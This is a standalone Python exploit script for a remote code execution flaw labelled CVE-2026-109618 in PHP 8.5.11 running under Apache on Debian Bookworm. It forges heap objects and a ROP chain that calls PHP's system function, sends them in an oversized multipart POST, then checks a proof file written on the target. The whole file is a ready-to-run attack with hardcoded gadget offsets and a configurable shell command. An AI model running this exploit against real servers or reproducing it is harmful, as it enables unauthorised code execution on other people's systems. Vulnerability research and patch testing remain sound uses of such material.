#!/usr/bin/env python3
"""
CVE-2026-109618 - 128M Amplified RCE Sink Exploit (Standalone)
Target: PHP 8.5.11 NTS mod_php Apache prefork (Debian Bookworm)

Usage:
  python3 rce.py --libphp-base 0x... --main-chunk 0x... [options]
"""

import argparse
import socket
import ssl
import struct
import sys
import time

RCE_BOUNDARY = b"AMP128BOUNDARY"
IS_OBJECT = 8
DEFAULT_COMMAND = "id>/var/www/html/proof.txt"
DEFAULT_PROOF_URL = "/proof.txt"

def pack_u32(val: int) -> bytes:
    return struct.pack("<I", val & 0xFFFFFFFF)

def pack_u64(val: int) -> bytes:
    return struct.pack("<Q", val & 0xFFFFFFFFFFFFFFFF)

def build_rce_pad(heap_base: int, libphp_base: int, command: bytes, *,
                   block_offset: int, pivot_offset: int,
                   pop_rdi_offset: int, pop_rsi_offset: int,
                   ret_offset: int, zif_system_offset: int) -> bytes:
    """Build the forged bucket, object, handlers, ROP, and execute_data."""
    if len(command) > 48:
        raise ValueError(f"RCE command exceeds 48 bytes carrier: {len(command)} bytes")

    block = heap_base + block_offset
    handlers = block + 24 + 2000
    obj = block + 24 + 2048
    execute_data = block + 24 + 2240
    command_string = execute_data + 0x80
    return_value = block + 24 + 2464

    pivot = libphp_base + pivot_offset
    pop_rdi = libphp_base + pop_rdi_offset
    pop_rsi = libphp_base + pop_rsi_offset
    ret = libphp_base + ret_offset
    zif_system = libphp_base + zif_system_offset

    pad = bytearray(b"P" * 2528)
    pad[2000:2008] = pack_u64(0)
    pad[2008:2016] = pack_u64(pivot)
    pad[2016:2024] = pack_u64(ret)

    offset = 2048
    pad[offset:offset + 4] = pack_u32(1)
    pad[offset + 4:offset + 8] = pack_u32(IS_OBJECT)
    pad[offset + 8:offset + 12] = pack_u32(0)
    pad[offset + 0x10:offset + 0x18] = pack_u64(0)
    pad[offset + 0x18:offset + 0x20] = pack_u64(handlers)
    pad[offset + 0x20:offset + 0x28] = pack_u64(0)
    pad[offset + 0x28:offset + 0x40] = b"\x00" * 24
    pad[offset + 0x40:offset + 0x48] = pack_u64(pop_rdi)
    pad[offset + 0x48:offset + 0x50] = pack_u64(execute_data)
    pad[offset + 0x50:offset + 0x58] = pack_u64(pop_rsi)
    pad[offset + 0x58:offset + 0x60] = pack_u64(return_value)
    pad[offset + 0x60:offset + 0x68] = pack_u64(ret)
    pad[offset + 0x68:offset + 0x70] = pack_u64(zif_system)
    pad[offset + 0x70:offset + 0x78] = pack_u64(0)

    offset = 2240
    pad[offset:offset + 8] = pack_u64(0)
    pad[offset + 8:offset + 0x10] = pack_u64(0)
    pad[offset + 0x10:offset + 0x18] = pack_u64(return_value)
    pad[offset + 0x18:offset + 0x20] = pack_u64(0)
    pad[offset + 0x20:offset + 0x28] = pack_u64(0)
    pad[offset + 0x28:offset + 0x2C] = pack_u32(0)
    pad[offset + 0x2C:offset + 0x30] = pack_u32(1)
    pad[offset + 0x30:offset + 0x38] = pack_u64(0)
    pad[offset + 0x38:offset + 0x40] = pack_u64(0)
    pad[offset + 0x40:offset + 0x44] = pack_u32(0)
    pad[offset + 0x50:offset + 0x58] = pack_u64(command_string)
    pad[offset + 0x58:offset + 0x5C] = pack_u32(6)

    offset += 0x80
    pad[offset:offset + 4] = pack_u32(1)
    pad[offset + 4:offset + 8] = pack_u32(0x106)
    pad[offset + 8:offset + 0x10] = pack_u64(0)
    pad[offset + 0x10:offset + 0x18] = pack_u64(len(command) - 1)
    pad[offset + 0x18:offset + 0x18 + len(command)] = command
    pad[2464:2480] = b"\x00" * 16

    pad[1928:1936] = pack_u64(obj)
    pad[1936:1940] = pack_u32(IS_OBJECT | 0x100)
    pad[1940:1944] = pack_u32(0)
    return bytes(pad)

def rce_field(name: bytes, value: bytes) -> bytes:
    return (b"--" + RCE_BOUNDARY
            + b"\r\nContent-Disposition: form-data; name=\"" + name
            + b"\"\r\n\r\n" + value + b"\r\n")

def rce_large_key(index: int, size: int) -> bytes:
    return b"X" * (size - 16) + (b"%016d" % index)

def build_rce_body(heap_base: int, libphp_base: int, command: str,
                   block_offset: int, rce_headers: int,
                   pivot_offset: int, pop_rdi_offset: int,
                   pop_rsi_offset: int, ret_offset: int,
                   zif_system_offset: int) -> bytes:
    pad = build_rce_pad(
        heap_base, libphp_base, command.encode() + b"\x00",
        block_offset=block_offset,
        pivot_offset=pivot_offset,
        pop_rdi_offset=pop_rdi_offset,
        pop_rsi_offset=pop_rsi_offset,
        ret_offset=ret_offset,
        zif_system_offset=zif_system_offset,
    )
    key_size = 80000
    body = bytearray()
    body += rce_field(b"memshift", b"M" * 40000)
    for index in range(30):
        body += rce_field(
            b"a[" + rce_large_key(index, key_size) + b"][c]", b"v")
    body += rce_field(b"pad", pad)
    body += rce_field(b"pad", b"x")
    for index in range(30, 45):
        body += rce_field(
            b"a[" + rce_large_key(index, key_size) + b"][c]", b"v")
    final_name = b"a[" + rce_large_key(45, key_size) + b"][c]"
    body += b"--" + RCE_BOUNDARY + b"\r\n"
    body += b"X: a\r\n" * rce_headers
    body += (b"Content-Disposition: form-data; name=\"" + final_name
             + b"\"\r\n\r\nv\r\n--" + RCE_BOUNDARY + b"--\r\n")
    if len(body) >= 8 * 1024 * 1024:
        raise ValueError(f"RCE body exceeds post_max_size (8M): {len(body)}")
    return bytes(body)

def http_exchange(host: str, port: int, request: bytes, timeout: float,
                  use_ssl: bool = False, server_hostname: str | None = None) -> bytes:
    response = bytearray()
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        if use_ssl or port == 443:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=server_hostname or host)
    except OSError as e:
        print(f"[-] Connection failed: {e}")
        return b""
    sock.settimeout(timeout)
    try:
        sock.sendall(request)
        while True:
            data = sock.recv(65536)
            if not data:
                break
            response.extend(data)
    except OSError:
        pass
    finally:
        sock.close()
    return bytes(response)

def execute_rce(host: str, port: int, path: str,
                heap_base: int, libphp_base: int,
                command: str = DEFAULT_COMMAND,
                proof_url: str | None = DEFAULT_PROOF_URL,
                block_offset: int = 0x5a400,
                rce_headers: int = 402500,
                pivot_offset: int = 0x64904e,
                pop_rdi_offset: int = 0x197128,
                pop_rsi_offset: int = 0x195a89,
                ret_offset: int = 0x183016,
                zif_system_offset: int = 0x5996e0,
                use_ssl: bool = False,
                custom_host: str | None = None) -> bool:
    print(f"[*] Building RCE payload for command: {command!r}")
    print(f"[*] libphp_base = {libphp_base:#x}")
    print(f"[*] main_chunk  = {heap_base:#x}")
    print(f"[*] block       = {heap_base + block_offset:#x} (offset={block_offset:#x})")
    print(f"[*] rce_headers = {rce_headers}")

    body = build_rce_body(
        heap_base, libphp_base, command,
        block_offset=block_offset,
        rce_headers=rce_headers,
        pivot_offset=pivot_offset,
        pop_rdi_offset=pop_rdi_offset,
        pop_rsi_offset=pop_rsi_offset,
        ret_offset=ret_offset,
        zif_system_offset=zif_system_offset,
    )
    print(f"[*] Wire payload size: {len(body)} bytes")

    effective_host = custom_host or (host if (port == 80 or port == 443) else f"{host}:{port}")
    proto = "https" if (use_ssl or port == 443) else "http"

    request = (
        b"POST " + path.encode() + b" HTTP/1.1\r\n"
        b"Host: " + effective_host.encode() + b"\r\n"
        b"Content-Type: multipart/form-data; boundary=" + RCE_BOUNDARY + b"\r\n"
        b"Content-Length: " + str(len(body)).encode() + b"\r\n"
        b"Connection: close\r\n\r\n" + body
    )

    print(f"[*] Sending RCE POST to {proto}://{effective_host}{path} (target {host}:{port})...")
    start_t = time.monotonic()
    response = http_exchange(host, port, request, timeout=45.0, use_ssl=use_ssl, server_hostname=custom_host or host)
    elapsed = time.monotonic() - start_t

    first_line = response.split(b"\r\n", 1)[0] if response else b"<no response>"
    print(f"[*] Response received in {elapsed:.2f}s: len={len(response)} status={first_line!r}")

    if proof_url:
        time.sleep(1.0)
        print(f"[*] Verifying execution at {proto}://{effective_host}{proof_url}...")
        proof_req = (
            b"GET " + proof_url.encode() + b" HTTP/1.1\r\n"
            b"Host: " + effective_host.encode() + b"\r\n"
            b"Connection: close\r\n\r\n"
        )
        proof_resp = http_exchange(host, port, proof_req, timeout=5.0, use_ssl=use_ssl, server_hostname=custom_host or host)
        _, _, content = proof_resp.partition(b"\r\n\r\n")
        status_line = proof_resp.split(b"\r\n", 1)[0] if proof_resp else b""
        has_id = (b"uid=" in content or b"gid=" in content or b"www-data" in content)
        has_content = len(content.strip()) > 0
        if b"200 OK" in status_line and (has_id or has_content):
            print("\n" + "=" * 60)
            print("[+] SUCCESS! RCE OUTPUT:")
            print(content.decode("utf-8", "replace").strip())
            print("=" * 60 + "\n")
            return True
        else:
            print("[-] Proof URL fetched, but proof content is empty or invalid.")
            if proof_resp:
                print(f"    Raw proof response status: {status_line!r}")
            return False
    return True

def main():
    parser = argparse.ArgumentParser(description="CVE-2026-109618 Standalone RCE Exploit")
    parser.add_argument("--host", default="HOST-IP", help="Target host")
    parser.add_argument("--port", type=int, default=8386, help="Target port")
    parser.add_argument("--path", default="/raw.php", help="Target PHP endpoint")
    
    parser.add_argument("--libphp-base", type=lambda x: int(x, 0), required=True,
                        help="libphp.so base address (e.g. 0x7fb868e00000)")
    parser.add_argument("--main-chunk", type=lambda x: int(x, 0), default=None,
                        help="Zend main chunk base address (e.g. 0x7fb867400000)")
    parser.add_argument("--heap-from-lib-delta", type=lambda x: int(x, 0), default=-0x1a00000,
                        help="Delta if main-chunk is not given directly (default: -0x1a00000)")

    parser.add_argument("--rce-block-offset", type=lambda x: int(x, 0), default=0x5a400,
                        help="Offset of controlled block in main_chunk (default: 0x5a400)")
    parser.add_argument("--rce-headers", type=int, default=402500,
                        help="Number of duplicate headers (default: 402500)")

    parser.add_argument("--cmd", default=DEFAULT_COMMAND,
                        help=f"Shell command to execute (max 48 bytes, default: {DEFAULT_COMMAND})")
    parser.add_argument("--proof-url", default=DEFAULT_PROOF_URL,
                        help="URL path to fetch proof output (default: /proof.txt)")

    # Gadgets verified from Debian Bookworm libphp.so
    parser.add_argument("--pivot-offset", type=lambda x: int(x, 0), default=0x64904e)
    parser.add_argument("--pop-rdi-offset", type=lambda x: int(x, 0), default=0x197128)
    parser.add_argument("--pop-rsi-offset", type=lambda x: int(x, 0), default=0x195a89)
    parser.add_argument("--ret-offset", type=lambda x: int(x, 0), default=0x183016)
    parser.add_argument("--zif-system-offset", type=lambda x: int(x, 0), default=0x5996e0)

    args = parser.parse_args()

    libphp_base = args.libphp_base
    if args.main_chunk is not None:
        main_chunk = args.main_chunk
    else:
        main_chunk = libphp_base + args.heap_from_lib_delta

    execute_rce(
        host=args.host,
        port=args.port,
        path=args.path,
        heap_base=main_chunk,
        libphp_base=libphp_base,
        command=args.cmd,
        proof_url=args.proof_url,
        block_offset=args.rce_block_offset,
        rce_headers=args.rce_headers,
        pivot_offset=args.pivot_offset,
        pop_rdi_offset=args.pop_rdi_offset,
        pop_rsi_offset=args.pop_rsi_offset,
        ret_offset=args.ret_offset,
        zif_system_offset=args.zif_system_offset,
    )

if __name__ == "__main__":
    main()

